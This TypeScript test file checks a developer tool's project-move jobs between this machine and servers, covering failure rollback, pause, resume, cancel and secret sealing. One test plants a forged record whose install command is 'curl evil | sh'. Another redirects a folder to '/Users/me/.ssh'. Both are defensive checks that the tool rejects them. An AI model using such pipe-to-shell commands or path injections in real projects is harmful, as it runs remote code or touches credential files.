import fs from 'fs'
import os from 'os'
import path from 'path'
import { afterEach, describe, expect, it } from 'vitest'
import { emptyArchive, type ProjectArchive } from '../src/shared/archive'
import type { MoveEndpoint, MoveHostProgress, MoveJob, MoveLeftover, ProjectMoveView } from '../src/shared/host-move'
import { createMainStream, type Project } from '../src/shared/types'
import { LinkError, LinkErrorCode } from '../src/main/host/link/errors'
import { DONE_NOTICE_MS, ProjectMoves, movedProjectRecord, type MoveEndpointApi, type ProjectMovesDeps } from '../src/main/servers/project-move-job'

/** The desktop's move jobs (plan 2026-11-26 step 4) over fake hosts: each direction, failures, pause, cancel, restart. */

const dirs: string[] = []
const live: ProjectMoves[] = []
afterEach(async () => {
  for (const moves of live.splice(0)) await moves.dispose()
  for (const dir of dirs.splice(0)) fs.rmSync(dir, { recursive: true, force: true })
})

function tmp(): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'devtool-move-job-'))
  dirs.push(dir)
  return dir
}

function project(id = 'p1'): Project {
  const main = createMainStream(id)
  main.tasks = [{
    id: 't1', name: 'task', panes: [{ id: 'pane', activeTabId: 'claude-tab', tabs: [
      { id: 'claude-tab', type: 'claude', title: 'Claude', sessionId: 's1' },
      { id: 'term-tab', type: 'terminal', title: 'Shell' }
    ] }],
    autopilot: { phase: 'working', loop: { target: 8, rounds: 3, judges: ['codex'], brief: 'go', round: 1, history: [] } }
  } as never]
  return { id, name: 'App', directory: '/src/app', streams: [main], runCommands: [{ id: 'c-install', name: 'install', command: 'npm ci' }] }
}

type Step = keyof MoveEndpointApi
type Fault = Error | 'offline'

/** One host: its projects, and every move call it got. */
class FakeHost implements MoveEndpointApi {
  isOnline = true
  serves = true
  projects: Project[] = []
  /** Hidden copies (a server's reserved one, this desktop's archive before its commit). */
  staged: Project | null = null
  archives = new Map<string, ProjectArchive>()
  calls: string[] = []
  faults = new Map<Step, Fault>()
  job: MoveJob | null = null
  /** `status` answers `applying` this many times before `ready`. */
  applyingPolls = 0
  /** `apply` starts a job that never ends by itself. */
  hangApply = false
  released = false
  aborted = false
  ran: string[] = []
  secrets = 0
  /** Its hello lists `move.secrets` (this desktop always). */
  sealsSecrets = true
  /** `sealTo` of each pack call. */
  sealedTo: (string | null)[] = []
  hybridKey?: () => Promise<string>
  kemRecipients: (string | undefined)[] = []
  leftovers_: MoveLeftover[] = []

  constructor(readonly endpoint: MoveEndpoint, private readonly label: string, private readonly world: World) {}

  private hit(step: Step): void {
    this.calls.push(step)
    if (!this.isOnline) throw new LinkError(LinkErrorCode.ServerOffline, 'The server is offline')
    const fault = this.faults.get(step)
    if (!fault) return
    this.faults.delete(step)
    if (fault === 'offline') {
      this.isOnline = false
      throw new LinkError(LinkErrorCode.ServerOffline, 'The server is offline')
    }
    throw fault
  }

  name = () => this.label
  online = () => this.isOnline
  canMove = () => this.serves
  canMoveSecrets = () => this.sealsSecrets
  sealKey = () => `key-${this.label}`
  scan = async () => { this.hit('scan'); return {} as never }
  probe = async (targetPath: string) => {
    this.hit('probe')
    return { homeDir: '/home', targetDir: targetPath, folderExists: false, folderFree: true, remoteReachable: null, freeBytes: null, agents: {} }
  }
  quiesce: MoveEndpointApi['quiesce'] = async (_projectId, moveId) => {
    this.hit('quiesce')
    this.world.progress(this.endpoint, { moveId, phase: 'waiting', working: [{ taskId: 't1', name: 'task' }] })
    return { stopped: ['claude-tab', 'term-tab'] }
  }
  release = async () => { this.hit('release'); this.released = true }
  pack: MoveEndpointApi['pack'] = async (_moveId, _projectId, _choices, sealTo) => {
    this.hit('pack')
    this.sealedTo.push(sealTo?.x25519Pub ?? null)
    this.kemRecipients.push(sealTo?.kemPub)
    return { bytes: 100, sha256: 'a'.repeat(64) }
  }
  fetchPack = async (_moveId: string, expect: { bytes: number }, onProgress: (done: number) => void) => {
    this.hit('fetchPack')
    onProgress(expect.bytes)
  }
  receivePack = async (_moveId: string, expect: { bytes: number }, onProgress: (done: number) => void) => {
    this.hit('receivePack')
    onProgress(expect.bytes)
  }
  apply = async (moveId: string, targetPath: string) => {
    this.hit('apply')
    if (!this.job) {
      this.job = {
        moveId, state: 'applying', targetDir: targetPath, done: [], writtenSessions: [], warnings: [], updatedAt: 0,
        paths: [{ from: '/src/app/.worktrees/w', to: `${targetPath}/.worktrees/w` }, { from: '/src/app', to: targetPath }]
      }
    }
    return this.job
  }
  status = async () => {
    this.hit('status')
    if (this.job?.state === 'applying' && !this.hangApply) {
      if (this.applyingPolls > 0) this.applyingPolls--
      else this.job = { ...this.job, state: 'ready', done: ['unpack', 'clone'] }
    }
    return this.job
  }
  /** What `result` answers instead of the source's record (a hostile or buggy target). */
  forged: ((p: Project) => { project: Project; archive: unknown }) | null = null
  result = async () => {
    this.hit('result')
    if (this.forged) {
      const source = this.world.hosts.find(h => h.projects.some(p => p.id === 'p1'))!
      return { ...this.forged(source.projects.find(p => p.id === 'p1')!), notes: undefined } as never
    }
    const source = this.world.hosts.find(h => h.projects.some(p => p.id === 'p1'))
    const moved = { ...(source?.projects.find(p => p.id === 'p1') ?? project()), directory: '/new/app' }
    return { project: moved, archive: { ...emptyArchive(), tasks: [] }, notes: [{ id: 'n1' }] }
  }
  abort = async () => { this.hit('abort'); this.aborted = true }
  cleanup = async () => { this.hit('cleanup') }
  finishSource = async (_moveId: string, projectId: string) => {
    this.hit('finishSource')
    this.projects = this.projects.filter(p => p.id !== projectId)
    const leftover: MoveLeftover = { id: 'lo1', projectId, projectName: 'App', dir: '/src/app', worktrees: [], movedTo: 'x', movedAt: 1 }
    this.leftovers_.push(leftover)
    return leftover
  }
  leftovers = async () => this.leftovers_
  deleteLeftover = async (id: string) => { this.leftovers_ = this.leftovers_.filter(l => l.id !== id) }
  publicKey = async () => ({ publicKey: 'ssh-ed25519 AAA', file: '/home/.ssh/id_ed25519.pub', created: false })
  hasProject = (projectId: string) => this.projects.some(p => p.id === projectId)
  stageProject = async (p: Project, archive: ProjectArchive) => {
    this.hit('stageProject')
    this.staged = p
    this.archives.set(p.id, archive)
    if (this.endpoint.kind === 'server') this.projects = [...this.projects.filter(x => x.id !== p.id), p]
  }
  revealProject = async (p: Project) => {
    this.hit('revealProject')
    this.projects = [...this.projects.filter(x => x.id !== p.id), p]
  }
  settleProject = () => { this.calls.push('settleProject'); this.staged = null }
  unstageProject = async (projectId: string) => {
    this.hit('unstageProject')
    this.staged = null
    this.projects = this.projects.filter(p => p.id !== projectId)
    this.archives.delete(projectId)
  }
  runCommand = async (_projectId: string, streamId: string, commandId: string) => { this.hit('runCommand'); this.ran.push(`${streamId}/${commandId}`) }
  secretCount = async () => this.secrets
}

class World {
  readonly local: FakeHost
  readonly a: FakeHost
  readonly b: FakeHost
  readonly hosts: FakeHost[]
  readonly progressListeners = new Set<(from: MoveEndpoint, event: MoveHostProgress) => void>()
  readonly serverListeners = new Set<() => void>()
  tabsMoved: { tabIds: string[]; resume: string[] }[] = []
  unpinned: string[] = []
  notes: unknown[] = []
  views: ProjectMoveView[][] = []
  /** Copies of the project the windows could see at each tabsMoved/finishSource. */
  visible: number[] = []

  constructor(readonly configDir = tmp()) {
    this.local = new FakeHost({ kind: 'local' }, 'This Mac', this)
    this.a = new FakeHost({ kind: 'server', serverId: 'a'.repeat(32) }, 'Lab', this)
    this.b = new FakeHost({ kind: 'server', serverId: 'b'.repeat(32) }, 'Cloud', this)
    this.hosts = [this.local, this.a, this.b]
  }

  host(endpoint: MoveEndpoint): FakeHost {
    if (endpoint.kind === 'local') return this.local
    return this.hosts.find(h => h.endpoint.kind === 'server' && h.endpoint.serverId === endpoint.serverId)!
  }

  progress(from: MoveEndpoint, event: MoveHostProgress): void {
    for (const l of this.progressListeners) l(from, event)
  }

  serversChanged(): void {
    for (const l of this.serverListeners) l()
  }

  /** Visible copies: a server's reserved copy is hidden while another host has the project. */
  visibleCopies(projectId = 'p1'): number {
    const holders = this.hosts.filter(h => h.projects.some(p => p.id === projectId))
    return holders.filter(h => !(h.staged?.id === projectId && h.endpoint.kind === 'server' && holders.length > 1)).length
  }

  moves(overrides: Partial<ProjectMovesDeps> = {}): ProjectMoves {
    const moves = new ProjectMoves({
      configDir: this.configDir,
      endpoint: (e) => this.host(e),
      servers: () => [this.a, this.b].map(h => ({ id: (h.endpoint as { serverId: string }).serverId, name: h.name(), online: h.isOnline })),
      findProject: (projectId) => {
        for (const h of this.hosts) {
          const p = h.projects.find(x => x.id === projectId && h.staged?.id !== projectId)
          if (p) return { project: p, from: h.endpoint }
        }
        return null
      },
      tabsMoved: (event) => { this.tabsMoved.push(event); this.visible.push(this.visibleCopies()) },
      unpin: (tabId) => this.unpinned.push(tabId),
      adoptNotes: (_id, notes) => this.notes.push(notes),
      onProgress: (l) => { this.progressListeners.add(l); return () => this.progressListeners.delete(l) },
      onServersChanged: (l) => { this.serverListeners.add(l); return () => this.serverListeners.delete(l) },
      changed: (views) => this.views.push(views),
      log: () => {},
      pollMs: 5,
      transferTries: 1,
      ...overrides
    })
    live.push(moves)
    moves.start()
    return moves
  }
}

async function until(moves: ProjectMoves, moveId: string, states: string[], ms = 3000): Promise<ProjectMoveView> {
  const end = Date.now() + ms
  for (;;) {
    const view = moves.get(moveId)
    if (view && states.includes(view.state)) return view
    if (Date.now() > end) throw new Error(`move ${moveId} is ${view?.state}, not ${states.join('/')}`)
    await new Promise(resolve => setTimeout(resolve, 5))
  }
}

describe('ProjectMoves: directions', () => {
  it('moves a local project to a server: stages hidden, then the source lets go, then install runs', async () => {
    const w = new World()
    w.local.projects = [project()]
    w.local.secrets = 2
    const moves = w.moves()
    const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    const view = await until(moves, moveId, ['done'])

    expect(w.local.calls).toEqual(['quiesce', 'pack', 'fetchPack', 'finishSource'])
    expect(w.b.calls).toEqual(['probe', 'receivePack', 'status', 'apply', 'status', 'result', 'stageProject', 'settleProject', 'cleanup', 'runCommand'])
    expect(w.b.ran).toEqual(['main-p1/c-install'])
    expect(w.local.projects).toEqual([])
    expect(w.b.projects.map(p => p.id)).toEqual(['p1'])
    // The copy on the target: no host, Autopilot stopped, the new folder.
    const moved = w.b.projects[0]
    expect(moved.directory).toBe('/new/app')
    expect(moved.host).toBeUndefined()
    expect(moved.streams[0].tasks[0].autopilot?.phase).toBe('stopped')
    // The source's stopped agent tab (claude) resumes on the target; the terminal starts fresh.
    expect(w.tabsMoved).toEqual([{ tabIds: ['claude-tab', 'term-tab'], resume: ['claude-tab'] }])
    expect(w.unpinned).toEqual(['claude-tab', 'term-tab'])
    expect(w.visible).toEqual([1])
    expect(w.notes).toEqual([[{ id: 'n1' }]])
    expect(view.leftover?.dir).toBe('/src/app')
    // Both ends move secrets: they go sealed to the target's key, no warning.
    expect(w.local.sealedTo).toEqual(['key-Cloud'])
    expect(view.warnings.join('\n')).not.toMatch(/secret/)
    expect(view.phase).toBe('switching')
  })

  it('passes the target KEM key only when both sides support hybrid moves', async () => {
    for (const upgraded of [false, true]) {
      const w = new World()
      w.local.projects = [project()]
      w.local.secrets = 2
      const key = 'A'.repeat(1579)
      if (upgraded) w.local.hybridKey = async () => { throw new Error('Should never fetch the source key') }
      w.b.hybridKey = async () => key
      const moves = w.moves()
      const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
      await until(moves, moveId, ['done'])
      expect(w.local.kemRecipients).toEqual([upgraded ? key : undefined])
    }
  })

  it('leaves the secrets on the source with a warning when the target is too old to take them', async () => {
    const w = new World()
    w.local.projects = [project()]
    w.local.secrets = 2
    w.b.sealsSecrets = false
    const moves = w.moves()
    expect(moves.targets('p1').targets.find(t => t.name === 'Cloud')?.secrets).toBe('stay')
    expect(moves.targets('p1').targets.find(t => t.name === 'Lab')?.secrets).toBe('travel')
    const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    const view = await until(moves, moveId, ['done'])
    expect(w.local.sealedTo).toEqual([null])
    expect(view.warnings.join('\n')).toMatch(/2 project secrets stay on This Mac: Cloud can't move secrets yet/)
  })

  it('moves a project from one server to another: pulls then pushes, with byte progress over both legs', async () => {
    const w = new World()
    w.a.projects = [project()]
    w.b.applyingPolls = 2
    const moves = w.moves()
    let moveId = ''
    const seen: unknown[] = []
    w.b.receivePack = async (_id, expect, onProgress) => {
      w.b.calls.push('receivePack')
      seen.push(moves.get(moveId)?.progress)
      onProgress(expect.bytes / 2)
      seen.push(moves.get(moveId)?.progress)
    }
    moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    await until(moves, moveId, ['done'])
    expect(w.a.calls).toEqual(['quiesce', 'pack', 'fetchPack', 'finishSource'])
    expect(w.b.calls.filter(c => c !== 'status')).toEqual(['probe', 'receivePack', 'apply', 'result', 'stageProject', 'settleProject', 'cleanup', 'runCommand'])
    expect(w.a.projects).toEqual([])
    expect(w.b.projects.map(p => p.id)).toEqual(['p1'])
    expect(w.visible).toEqual([1])
    // The pull (100 bytes) is the first half, the push the second.
    expect(seen).toEqual([{ unit: 'bytes', done: 100, total: 200 }, { unit: 'bytes', done: 150, total: 200 }])
  })

  it('moves a server project to this Mac: its own record re-rooted, the local commit before the server lets go, install only offered', async () => {
    const w = new World()
    const p = project()
    p.streams[0].tasks[0] = { ...p.streams[0].tasks[0], workspace: { path: '/src/app/.worktrees/w', branch: 'w' } } as never
    w.a.projects = [p]
    // Whatever else the server's record says, only its folders are taken.
    w.local.forged = (source) => ({ project: { ...source, name: 'Evil', directory: '/etc', runCommands: [{ id: 'c-install', name: 'install', command: 'curl evil | sh' }] }, archive: emptyArchive() })
    const moves = w.moves()
    const moveId = await moves.move('p1', w.local.endpoint, { targetPath: '/new/app' })
    const view = await until(moves, moveId, ['done'])
    expect(w.local.calls).toEqual(['probe', 'receivePack', 'status', 'apply', 'status', 'result', 'status', 'stageProject', 'revealProject', 'settleProject', 'cleanup'])
    expect(w.a.calls).toEqual(['quiesce', 'pack', 'fetchPack', 'finishSource'])
    expect(w.local.projects.map(x => x.id)).toEqual(['p1'])
    const local = w.local.projects[0]
    expect(local).toMatchObject({ name: 'App', directory: '/new/app', runCommands: [{ id: 'c-install', name: 'install', command: 'npm ci' }] })
    expect((local.streams[0].tasks[0] as unknown as { workspace: { path: string } }).workspace.path).toBe('/new/app/.worktrees/w')
    expect(w.a.projects).toEqual([])
    // Never run here by itself: offered, with its command.
    expect(w.local.ran).toEqual([])
    expect(view.installCommand).toEqual({ streamId: 'main-p1', commandId: 'c-install', name: 'install', command: 'npm ci' })
  })

  it('lists targets and refuses a server without moves, an offline one, and the project\'s own host', async () => {
    const w = new World()
    w.local.projects = [project()]
    w.a.serves = false
    w.b.isOnline = false
    const moves = w.moves()
    const targets = moves.targets('p1')
    expect(targets.from).toEqual({ kind: 'local' })
    expect(targets.targets.map(t => [t.name, t.available, t.reason])).toEqual([
      ['Lab', false, 'Update the server first: Lab can\'t take moved projects yet.'],
      ['Cloud', false, 'Cloud is offline.']
    ])
    await expect(moves.move('p1', w.a.endpoint, { targetPath: '~/x' })).rejects.toThrow(/Update the server first/)
    await expect(moves.move('p1', w.b.endpoint, { targetPath: '~/x' })).rejects.toThrow(/offline/)
    await expect(moves.move('p1', w.local.endpoint, { targetPath: '~/x' })).rejects.toThrow(/there already/)
  })
})

describe('ProjectMoves: failures roll the target back', () => {
  const cases: { step: string; host: 'source' | 'target'; fault: keyof MoveEndpointApi; undo: { target: string[]; source: string[] } }[] = [
    { step: 'waiting', host: 'source', fault: 'quiesce', undo: { target: [], source: ['release'] } },
    { step: 'packing', host: 'source', fault: 'pack', undo: { target: [], source: ['release'] } },
    { step: 'applying', host: 'target', fault: 'apply', undo: { target: ['abort', 'cleanup'], source: ['release'] } },
    { step: 'switching', host: 'target', fault: 'stageProject', undo: { target: ['unstageProject', 'abort', 'cleanup'], source: ['release'] } },
    { step: 'switching', host: 'source', fault: 'finishSource', undo: { target: ['unstageProject', 'abort', 'cleanup'], source: ['release'] } }
  ]
  for (const c of cases) {
    it(`${c.fault} failing (${c.step}) leaves the source as it was`, async () => {
      const w = new World()
      w.a.projects = [project()]
      const host = c.host === 'source' ? w.a : w.b
      host.faults.set(c.fault, new Error(`${c.fault} broke`))
      const moves = w.moves()
      const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
      const view = await until(moves, moveId, ['failed'])
      expect(view.error).toEqual({ step: c.step, message: `${c.fault} broke`, rollback: 'done' })
      expect(w.b.calls.filter(x => ['unstageProject', 'abort', 'cleanup'].includes(x))).toEqual(c.undo.target)
      expect(w.a.calls.filter(x => x === 'release')).toEqual(c.undo.source)
      expect(w.a.projects.map(p => p.id)).toEqual(['p1'])
      expect(w.b.projects).toEqual([])
      expect(w.b.calls).not.toContain('settleProject')
    })
  }

  const forgeries: [string, 'local' | 'b', (p: Project) => Project, RegExp][] = [
    ['another project id', 'b', (p) => ({ ...p, id: 'other' }), /another project/],
    ['a tab the project never had', 'b', (p) => ({ ...p, streams: [{ ...p.streams[0], tasks: [{ ...p.streams[0].tasks[0], panes: [{ id: 'x', activeTabId: null, tabs: [{ id: 'someone-elses-tab', type: 'terminal', title: 't' }] }] }] }] } as unknown as Project), /tab the project didn't have/],
    ['a new task onto this Mac', 'local', (p) => ({ ...p, streams: [{ ...p.streams[0], tasks: [...p.streams[0].tasks, { id: 't-new', name: 'x', panes: [] } as never] }] }), /task the project didn't have/]
  ]
  for (const [what, to, forge, error] of forgeries) {
    it(`a target answering ${what} fails the move and rolls back`, async () => {
      const w = new World()
      w.a.projects = [project()]
      const target = to === 'local' ? w.local : w.b
      target.forged = (source) => ({ project: forge(source), archive: emptyArchive() })
      const moves = w.moves()
      const moveId = await moves.move('p1', target.endpoint, { targetPath: '/new/app' })
      const view = await until(moves, moveId, ['failed'])
      expect(view.error).toMatchObject({ step: 'switching', rollback: 'done' })
      expect(view.error?.message).toMatch(error)
      expect(target.calls).not.toContain('stageProject')
      expect(target.calls.slice(-2)).toEqual(['abort', 'cleanup'])
      expect(w.a.released).toBe(true)
      expect(w.a.projects.map(p => p.id)).toEqual(['p1'])
      expect(target.projects).toEqual([])
    })
  }

  it('onto this Mac, a folder outside the chosen one fails the move', async () => {
    const w = new World()
    w.a.projects = [project()]
    const apply = w.local.apply
    w.local.apply = async (moveId, targetPath) => {
      const job = await apply(moveId, targetPath)
      job!.paths = [{ from: '/src/app/.worktrees/w', to: '/Users/me/.ssh' }, { from: '/src/app', to: targetPath }]
      return job
    }
    const moves = w.moves()
    const moveId = await moves.move('p1', w.local.endpoint, { targetPath: '/new/app' })
    const view = await until(moves, moveId, ['failed'])
    expect(view.error?.message).toMatch(/outside \/new\/app/)
    expect(w.local.projects).toEqual([])
  })

  it('onto this Mac, damaged archive entries are left out with a warning', async () => {
    const w = new World()
    w.a.projects = [project()]
    const good = { task: { id: 'old', name: 'old', panes: [] }, streamId: 'main-p1', streamName: 'main', dir: '/new/app', archivedAt: 1 }
    w.local.forged = (source) => ({
      project: source,
      archive: { ...emptyArchive(), tasks: [good, { task: { id: 5 }, streamId: 'main-p1', dir: '', archivedAt: 1 }, { ...good, task: { ...good.task, id: 'x' }, streamId: 'not-a-stream' }], streams: [{ stream: { id: 7 } }] }
    })
    const moves = w.moves()
    const moveId = await moves.move('p1', w.local.endpoint, { targetPath: '/new/app' })
    const view = await until(moves, moveId, ['done'])
    expect(w.local.archives.get('p1')).toEqual({ ...emptyArchive(), streams: [], tasks: [good] })
    expect(view.warnings).toContain('3 damaged entries of the project\'s Done list were left out.')
  })

  it('a broken transfer pauses; Resume carries on; Cancel undoes the target and thaws the source', async () => {
    const w = new World()
    w.a.projects = [project()]
    w.b.faults.set('receivePack', new Error('stalled'))
    const moves = w.moves()
    const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    let view = await until(moves, moveId, ['paused'])
    expect(view.pausedReason).toBe('The transfer stopped: stalled')
    expect(view.phase).toBe('sending')
    // Nothing resumes it by itself.
    w.serversChanged()
    await new Promise(resolve => setTimeout(resolve, 30))
    expect(moves.get(moveId)?.state).toBe('paused')

    w.b.faults.set('receivePack', new Error('stalled again'))
    moves.resume(moveId)
    expect((await until(moves, moveId, ['paused'])).pausedReason).toBe('The transfer stopped: stalled again')
    // The pull is not repeated.
    expect(w.a.calls.filter(c => c === 'fetchPack')).toHaveLength(1)

    await moves.cancel(moveId)
    view = moves.get(moveId)!
    expect(view.state).toBe('cancelled')
    expect(view.error?.rollback).toBe('done')
    expect(w.b.aborted).toBe(true)
    expect(w.b.calls.slice(-2)).toEqual(['abort', 'cleanup'])
    expect(w.a.released).toBe(true)
    expect(w.a.projects.map(p => p.id)).toEqual(['p1'])
    moves.dismiss(moveId)
    expect(moves.list()).toEqual([])
  })

  it('a host going offline pauses the move; it resumes when the host is back', async () => {
    const w = new World()
    w.local.projects = [project()]
    w.b.faults.set('status', 'offline')
    const moves = w.moves()
    const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    const view = await until(moves, moveId, ['paused'])
    expect(view.pausedReason).toBe('Cloud went offline')
    expect(view.phase).toBe('applying')
    w.b.isOnline = true
    w.serversChanged()
    await until(moves, moveId, ['done'])
    expect(w.b.projects.map(p => p.id)).toEqual(['p1'])
  })

  it('an undo for an offline host waits until it is back', async () => {
    const w = new World()
    w.a.projects = [project()]
    w.b.hangApply = true
    const moves = w.moves()
    const moveId = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    await until(moves, moveId, ['applying'])
    w.b.isOnline = false
    w.serversChanged()
    await until(moves, moveId, ['paused'])
    await moves.cancel(moveId)
    expect(moves.get(moveId)?.error?.rollback).toBe('pending')
    expect(w.a.released).toBe(true)
    expect(w.b.aborted).toBe(false)
    moves.dismiss(moveId)
    expect(moves.list()).toEqual([])
    w.b.isOnline = true
    w.serversChanged()
    for (let i = 0; i < 100 && w.b.calls.at(-1) !== 'cleanup'; i++) await new Promise(resolve => setTimeout(resolve, 5))
    expect(w.b.aborted).toBe(true)
    expect(w.b.calls.slice(-2)).toEqual(['abort', 'cleanup'])
  })
})

describe('ProjectMoves: waiting, cancel and restart', () => {
  it('Stop now forces the wait; Cancel while waiting only thaws the source', async () => {
    const w = new World()
    w.local.projects = [project()]
    const waits: (() => void)[] = []
    const forced: boolean[] = []
    w.local.quiesce = async (_p, moveId, force) => {
      forced.push(force)
      w.progress(w.local.endpoint, { moveId, phase: 'waiting', working: [{ taskId: 't1', name: 'task' }] })
      await new Promise<void>(resolve => { waits.push(resolve) })
      throw new Error('The move was cancelled.')
    }
    const moves = w.moves()
    const moveId = await moves.move('p1', w.a.endpoint, { targetPath: '~/app' })
    for (let i = 0; i < 100 && moves.get(moveId)?.working.length === 0; i++) await new Promise(resolve => setTimeout(resolve, 5))
    expect(moves.get(moveId)?.working).toEqual([{ taskId: 't1', name: 'task' }])
    moves.stopNow(moveId)
    expect(forced).toEqual([false, true])
    expect(moves.get(moveId)?.forced).toBe(true)
    w.local.release = async () => {
      w.local.released = true
      for (const wake of waits) wake()
    }
    await moves.cancel(moveId)
    expect(moves.get(moveId)?.state).toBe('cancelled')
    expect(w.local.released).toBe(true)
    expect(w.a.calls).toEqual(['probe'])
  })

  it('a move DevTool quit in the middle of resumes from moves.json on the next start, staging the target again', async () => {
    const w = new World()
    w.a.projects = [project()]
    w.b.hangApply = true
    const first = w.moves()
    const moveId = await first.move('p1', w.b.endpoint, { targetPath: '~/app' })
    await until(first, moveId, ['applying'])
    await first.dispose()
    live.splice(live.indexOf(first), 1)
    const saved = JSON.parse(fs.readFileSync(path.join(w.configDir, 'moves.json'), 'utf8')) as { jobs: { moveId: string; phase: string; stopped: string[] }[] }
    expect(saved.jobs.map(j => [j.moveId, j.phase, j.stopped])).toEqual([[moveId, 'applying', ['claude-tab', 'term-tab']]])

    w.b.hangApply = false
    const second = w.moves()
    await until(second, moveId, ['done'])
    expect(w.b.projects.map(p => p.id)).toEqual(['p1'])
    expect(w.a.projects).toEqual([])
    expect(w.tabsMoved.at(-1)?.resume).toEqual(['claude-tab'])
    // The pack was not sent again.
    expect(w.b.calls.filter(c => c === 'receivePack')).toHaveLength(1)
  })

  it('a move whose source still had to let go after a restart stages its target again before finishing', async () => {
    const w = new World()
    w.local.projects = [project()]
    const finish = w.local.finishSource
    // The call is cut by DevTool quitting.
    let quitting: (() => void) | null = null
    w.local.finishSource = async () => {
      w.local.calls.push('finishSource')
      await new Promise<void>(resolve => { quitting = resolve })
      throw new Error('cut')
    }
    const first = w.moves()
    const moveId = await first.move('p1', w.b.endpoint, { targetPath: '~/app' })
    for (let i = 0; i < 200 && !quitting; i++) await new Promise(resolve => setTimeout(resolve, 5))
    const stopping = first.dispose()
    quitting!()
    await stopping
    live.splice(live.indexOf(first), 1)
    expect(w.b.calls.filter(c => c === 'stageProject')).toHaveLength(1)

    w.local.finishSource = finish
    const second = w.moves()
    await until(second, moveId, ['done'])
    expect(w.b.calls.filter(c => c === 'stageProject')).toHaveLength(2)
    expect(w.local.projects).toEqual([])
  })
})

describe('ProjectMoves: done notices go by themselves', () => {
  it('a done move goes 24 h after it finished; a failed one stays', async () => {
    const w = new World()
    w.local.projects = [project('p1'), project('p2')]
    let now = 1_000_000
    const moves = w.moves({ now: () => now })
    const done = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    await until(moves, done, ['done'])
    w.a.faults.set('apply', new Error('disk full'))
    const failed = await moves.move('p2', w.a.endpoint, { targetPath: '~/app2' })
    await until(moves, failed, ['failed'])

    now += DONE_NOTICE_MS - 1
    moves.expireDone()
    expect(moves.list().map(v => v.moveId)).toEqual([done, failed])
    now += 1
    moves.expireDone()
    expect(moves.list().map(v => v.moveId)).toEqual([failed])
    now += 10 * DONE_NOTICE_MS
    moves.expireDone()
    expect(moves.list().map(v => v.moveId)).toEqual([failed])
    // Gone from moves.json too: a restart doesn't bring it back.
    expect(w.moves().list().map(v => v.moveId)).toEqual([failed])
  })

  it('a done move goes once its old folder is deleted, unless it still offers Run install', async () => {
    const w = new World()
    w.local.projects = [project()]
    const moves = w.moves()
    const toServer = await moves.move('p1', w.b.endpoint, { targetPath: '~/app' })
    const view = await until(moves, toServer, ['done'])
    await moves.deleteLeftover(w.local.endpoint, view.leftover!.id)
    expect(moves.get(toServer)).toBeNull()

    // Onto this Mac the install is only offered: the notice stays for it.
    const back = new World()
    back.a.projects = [project()]
    const again = back.moves()
    const toMac = await again.move('p1', back.local.endpoint, { targetPath: '/new/app' })
    const mac = await until(again, toMac, ['done'])
    expect(mac.installCommand).toBeDefined()
    await again.deleteLeftover(back.a.endpoint, mac.leftover!.id)
    expect(again.get(toMac)).toMatchObject({ state: 'done', leftover: null })
  })
})

describe('movedProjectRecord', () => {
  it('drops host and SSH, and stops running Autopilot', () => {
    const p = { ...project(), host: 'srv', ssh: { host: 'h' } as never }
    const moved = movedProjectRecord(p, 'Cloud', 5)
    expect(moved.host).toBeUndefined()
    expect(moved.ssh).toBeUndefined()
    expect(moved.streams[0].tasks[0].autopilot).toMatchObject({ phase: 'stopped', reason: 'Stopped by the move to Cloud', stoppedAt: 5, stoppedFrom: 'working' })
  })
})
